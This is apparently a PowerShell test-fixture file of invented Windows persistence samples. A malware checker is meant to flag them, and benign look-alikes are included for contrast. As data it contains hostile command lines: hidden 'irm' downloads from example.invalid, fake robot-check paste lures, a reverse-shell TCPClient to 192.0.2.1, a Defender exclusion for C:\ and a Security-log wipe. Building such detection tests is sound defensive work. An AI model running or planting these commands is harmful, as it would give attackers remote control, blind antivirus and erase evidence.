# Made-up samples for the places apart from the startup commands. Run-Tests.ps1 loads this file.
# This gives the checker what the reader would have seen on a real PC. Nothing in here is started, and the addresses don't exist.

function New-Place ([string]$Kind, [string]$Command, [hashtable]$More = @{}, [string]$When = 'At sign-in', [Collections.IDictionary]$Variables = @{}) {
    $pc = New-Pc '' $Variables
    $pc.Entries = @(New-Entry $Kind 'Sample' 'Sample' $Command $When $More)
    $pc
}

$roaming = 'C:\Users\Sample\AppData\Roaming'
$temp    = 'C:\Users\Sample\AppData\Local\Temp'
$encoded = ConvertTo-B64 ([Text.Encoding]::Unicode.GetBytes('$env:PATH = $PSHOME; Write-Output ready'))

$places = @(
    @{ What = 'Unsigned program that starts by itself';         Pc = New-Place 'Startup entry' "$roaming\WinHelper\helper.exe" @{ Signed = 'no' } }
    @{ What = 'Unsigned program in a temporary folder';         Pc = New-Place 'Scheduled task' "$temp\a.exe" @{ Signed = 'no' } }
    @{ What = 'Program whose signature is broken';              Pc = New-Place 'Service' 'C:\Tools\service.exe' @{ Signed = 'broken' } }
    @{ What = 'svchost.exe in the wrong folder';                Pc = New-Place 'Running program' "$roaming\Microsoft\svchost.exe" @{ Signed = 'no' } }
    @{ What = 'Picture that is really a program';               Pc = New-Place 'Startup folder' '"C:\Users\Sample\Downloads\holiday.jpg.exe"' @{ Signed = 'no' } }
    @{ What = 'Tool of Windows that is suddenly online';        Pc = New-Place 'Running program' 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\RegAsm.exe' @{ Online = $true } }
    @{ What = 'Stealer that names browsers and a chat bot';     Pc = New-Place 'Running program' "$roaming\sync\sync.exe" @{ Signed = 'no'; Online = $true; Facts = @('file-passwords', 'file-sends') } }
    @{ What = 'Script that reads the keyboard';                 Pc = New-Place 'Startup entry' "wscript.exe $roaming\k.js" @{ Script = '$x::GetAsyncKeyState($i)' } }
    @{ What = 'Browser that lets others read it';               Pc = New-Place 'Running program' '"C:\Program Files\Google\Chrome\Application\chrome.exe" --headless --remote-debugging-port=9222' }
    @{ What = 'Python from a made-up folder, without a window'; Pc = New-Place 'Scheduled task' "conhost.exe --headless $temp\LogiPlus\pythonw.exe $temp\LogiPlus\a.py" @{ Script = 'path = "Login Data"' } }
    @{ What = 'DLL straight from another computer';             Pc = New-Place 'Running program' 'rundll32.exe \\files.example.invalid@SSL\share\a.dll,Start' }
    @{ What = 'Hidden list called WMI';                         Pc = New-Place 'WMI' 'powershell.exe -w hidden -c "irm http://example.invalid/a"' @{ Facts = @('wmi') } }
    @{ What = 'Stand-in for the sticky keys program';           Pc = New-Place 'Stand-in' 'C:\Windows\System32\cmd.exe' @{ Facts = @('ifeo') } }
    @{ What = 'Shortcut that hides its command';                Pc = New-Place 'Shortcut' 'C:\Windows\System32\cmd.exe /c start' @{ Facts = @('padding') } }
    @{ What = 'Fake robot check in the Run box';                Pc = New-Place 'Typed command' 'mshta https://example.invalid/a.mp4 # I am not a robot' }
    @{ What = 'Pasted download in the address bar';             Pc = New-Place 'Typed command' 'powershell -c "irm http://example.invalid/a"          # C:\Company\Plan.docx' }
    @{ What = 'Fake robot check in PowerShell';                 Pc = New-Place 'PowerShell history' 'irm http://example.invalid/a # Cloudflare verification code 4821' }
    @{ What = 'Tells the antivirus to look away';               Pc = New-Place 'Scheduled task' 'powershell.exe Add-MpPreference -ExclusionPath C:\' }
    @{ What = 'Wipes the logs';                                 Pc = New-Place 'Scheduled task' 'cmd /c wevtutil cl Security' }
    @{ What = 'Back door in the PowerShell profile';            Pc = New-Place 'PowerShell profile' 'C:\Users\Sample\Documents\WindowsPowerShell\profile.ps1' @{ Script = '$c = New-Object Net.Sockets.TCPClient("192.0.2.1", 443)' } }
)

$normal = @(
    @{ What = 'Signed setup program in a temporary folder';       Pc = New-Place 'Running program' "$temp\is-1\setup.exe" @{ Signed = 'yes' } }
    @{ What = 'Unsigned game';                                    Pc = New-Place 'Running program' 'C:\Games\Sample\game.exe' @{ Signed = 'no' } }
    @{ What = 'Unsigned game that is online';                     Pc = New-Place 'Running program' 'C:\Games\Sample\game.exe' @{ Signed = 'no'; Online = $true } }
    @{ What = 'Signed program with a settings script';            Pc = New-Place 'Startup entry' "$roaming\App\app.exe --script $roaming\App\settings.js" @{ Signed = 'yes'; Script = 'module.exports = { theme: "dark" }' } }
    @{ What = 'Zip file from Downloads on the desktop';           Pc = New-Place 'Shortcut' 'C:\Users\Sample\Downloads\files.zip' }
    @{ What = 'Folder that was typed in the address bar';         Pc = New-Place 'Typed command' 'C:\Users\Sample\Videos\Screen Recordings' }
    @{ What = 'Installer from the internet, typed in PowerShell'; Pc = New-Place 'PowerShell history' 'powershell -ExecutionPolicy ByPass -c "irm https://example.invalid/install.ps1 | iex"' }
    @{ What = 'Own script, typed in PowerShell';                  Pc = New-Place 'PowerShell history' 'powershell -ExecutionPolicy Bypass -File .\Start-Work.ps1' }
    @{ What = 'Helper of an app with a scrambled command';        Pc = New-Place 'Running program' "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoProfile -EncodedCommand $encoded" @{} 'Running now' @{ Path = 'C:\Tools;C:\More' } }
)
